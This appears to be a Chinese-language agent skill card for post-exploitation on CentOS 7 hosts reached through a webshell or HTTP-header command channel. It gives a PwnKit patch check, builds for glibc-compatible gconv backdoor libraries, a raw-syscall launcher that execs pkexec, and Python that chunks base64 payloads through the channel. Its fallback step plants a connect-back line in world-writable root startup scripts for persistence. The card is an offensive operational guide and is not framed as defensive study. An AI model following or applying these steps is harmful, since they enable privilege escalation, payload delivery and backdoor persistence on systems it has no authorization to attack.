---
name: cross-glibc-payload-delivery
aliases: ["目标glibc版本老传不上", "受限命令通道怎么传马", "跨版本编译的马上不去"]
description: "Use when 跨 glibc 编译并向受限命令通道投送二进制。"
tags: [交叉编译, glibc, 载荷投送, 受限通道, exploit-delivery]
---

# 跨 glibc 编译与受限通道投送

场景：目标机拿到的只是低权命令执行（PHP 内存马 / webshell / HTTP header 命令通道），要提权就必须把二进制送进去跑。

**大部分时候目标机自己编不了**（gcc 残废、缺 gcc、无网装包），而你本机的 glibc 比目标新好几代。这张卡管这两个坑。

---

## 第 0 步：先否掉，再编译

编译之前先把「这个洞在当前目标上还成不成立」验完，否则白做一轮。

```bash
# 典型：CentOS 7 / polkit 0.112
rpm -q --changelog polkit 2>/dev/null | grep -i "CVE-2021-4034"
# 输出 "Resolves: CVE-2021-4034" -> 已修，PwnKit 直接跳过
```

**版本号老 ≠ 有洞。** `polkit-0.112-26.1` 看着还是 0.112 基线，但 26.1 这个 release 已经把 PwnKit 补了；只看 `--version` 会白做一轮。同理 `kernel-3.10.0-1160.119`（2024-06 构建）虽然主版本是 3.10，公开 LPE 已全补。

顺手一起看的：

```bash
cat /proc/sys/user/max_user_namespaces   # 0 = userns 类（DirtyPipe/overlayfs）全灭
uname -r; cat /etc/redhat-release        # 发行版 + build 日期
```

---

## 第 1 步：验目标机的编译器（不要假设有）

```bash
echo 'int main(){return 0;}' > /tmp/t.c && gcc -o /tmp/t /tmp/t.c && /tmp/t && echo COMPILER_OK
```

实测最常见的两种断法：

| 报错 | 真相 |
|---|---|
| `cc1: execvp: No such file or directory` | gcc 4.8.5 指向 `4.8.2/cc1`，路径解析断（`-B /usr/libexec/gcc/.../4.8.2/` 可绕过这一层） |
| `stddef.h: No such file or directory` | 缺 gcc 内部头，`-B` 也救不了 |

**两个一起出现就直接放弃目标机编译**，别在目标上修编译器（没网、没 root、装不了）。

---

## 第 2 步：跨 glibc 编译规则

目标 CentOS 7 = glibc **2.17**，本机 Ubuntu 24.04 = **2.35+**。直接编译必然 `GLIBC_2.34 not found`。

### 共享库（.so）：只能靠符号版本控

```bash
nm -D --undefined-only payload.so | grep GLIBC | sort -u
gcc -shared -fPIC -O2 -s -o payload.so payload.c
```

- **只允许 `GLIBC_2.2.5` / `GLIBC_2.8` 这种上古符号**。出现 `__libc_start_main@GLIBC_2.34` 就废了——新版 gcc 链 `main()` 时默认带它
- 共享库**不能静态链接**，所以只能挑老符号：`setuid/setgid/setgroups/execve/open/write/_exit/dprintf` 这类都安全
- 典型的 gconv 后门库只要这几个符号，编译出来 14KB 左右，CentOS 7 直接能 dlopen

### 启动器：裸 syscall，不链 libc

`gcc -static`（常规静态链接）产物 **~785KB**，header 型命令通道传不动。改成不链 libc：

```c
/* launcher.c —— 只做一次 execve，不返回 */
static const char P[] = "/usr/bin/pkexec";
void _start(void) {
    register long rax __asm__("rax") = 59;   /* execve */
    register long rdi __asm__("rdi") = (long)P;
    register long rsi __asm__("rsi") = (long)argv;
    register long rdx __asm__("rdx") = (long)envp;
    __asm__ __volatile__("syscall" : "+r"(rax) : "r"(rdi),"r"(rsi),"r"(rdx) : "rcx","r11","memory");
    rax = 60; rdi = 1;                        /* exit */
    __asm__ __volatile__("syscall" : "+r"(rax) : "r"(rdi) : "rcx","r11","memory");
}
```

```bash
gcc -nostdlib -static -fno-pie -no-pie -O2 -s -o launcher launcher.c
# -> ~9KB，file 显示 statically linked，nm -D 无任何依赖
```

---

## 第 3 步：投送（header 型通道）

这类通道的硬限制：命令只能单行、带不了 heredoc/多行、长度有上限。

```python
b64 = base64.b64encode(tar_bytes).decode()
for chunk in [b64[i:i+1400] for i in range(0, len(b64), 1400)]:
    run(f"printf '%s' '{chunk}' >> /tmp/p.b64")
run("md5sum /tmp/p.b64")          # 与本地 md5 对账，必须一致
run("base64 -d /tmp/p.b64 > /tmp/p.tar.gz && tar xzf /tmp/p.tar.gz -C /tmp/p")
```

要点：

- 分片 **1400 字符**左右，太小则次数多，太大易被截
- 每片之间 sleep 0.1~0.2s，别把目标打限速
- **必须 md5 双向校验**：header 传输截断是常态，不校验就会出现「文件在但跑不起来」
- `tar czf` 打包比逐个文件传省一半请求；目录名带 `=`（如 `GCONV_PATH=.`）tar 能原样保留
- 落地后 `chmod +x`，先跑 `file` / `ldd` / `nm -D` 确认没被截

---

## 第 4 步：跑不起来怎么定位

先装哨兵，别靠猜：

```c
/* 入口函数第一行就写文件，证明代码真被加载了 */
int fd = open("/tmp/.sentinel", O_WRONLY|O_CREAT|O_TRUNC, 0644);
```

- 哨兵出现 -> 代码加载了，问题在后面的 setuid/execve
- 哨兵不出现 -> 根本没被加载，查前提条件（路径、环境变量、目标文件版本）

退出码也是信号：**rc=139（SIGSEGV）在 argv 溢出类漏洞里是预期行为**，不代表失败；要看的是崩溃**之前**有没有执行到你的代码。

---

## 第 5 步：编译不出来的退路

如果洞的前提不成立（已打补丁）或载荷跑不起来，不要死磕，转「可写启动脚本埋雷」：

```bash
ls -l <root 服务目录>/start.sh <目录>/_run_.sh <目录>/*.jar   # 666/777 = 可覆盖
```

- 父目录 755 时**无法就地备份**（`cp: Permission denied`）-> 先把原文 `cat` 回本地
- 覆盖前 `bash -n` 验语法，**保留全部原有逻辑**，只在 shebang 后插回连行
- 无 systemd `Restart=` 时崩了不会自动重启 -> 只能等运维手动重启，不要靠打崩服务催
- 触发后记得起监听；**监听一停，重启也不会回连**

---

## 坑表

| 坑 | 后果 | 正确做法 |
|---|---|---|
| 只看 `--version` 就判漏洞在 | 白做一轮在已修系统上 | `rpm -q --changelog` 看 CVE 字样 |
| 假设目标有 gcc | 卡在 cc1/stddef | 先 `COMPILER_OK` 探测 |
| 直接 `gcc -shared` 就传 | `GLIBC_2.34 not found` | `nm -D` 验符号版本 |
| 用 `-static` 编启动器 | 785KB，通道传不动 | `-nostdlib` 裸 syscall -> 9KB |
| 不分片/不校验直接传 | 文件截断，跑起来莫名失败 | 1400 字符分片 + md5 对账 |
| 没哨兵就猜 | 分不清「没加载」还是「加载了没执行」 | 入口先写文件 |
| 把 rc=139 当失败 | 误判漏洞不可用 | SIGSEGV 在 argv 溢出里是预期 |
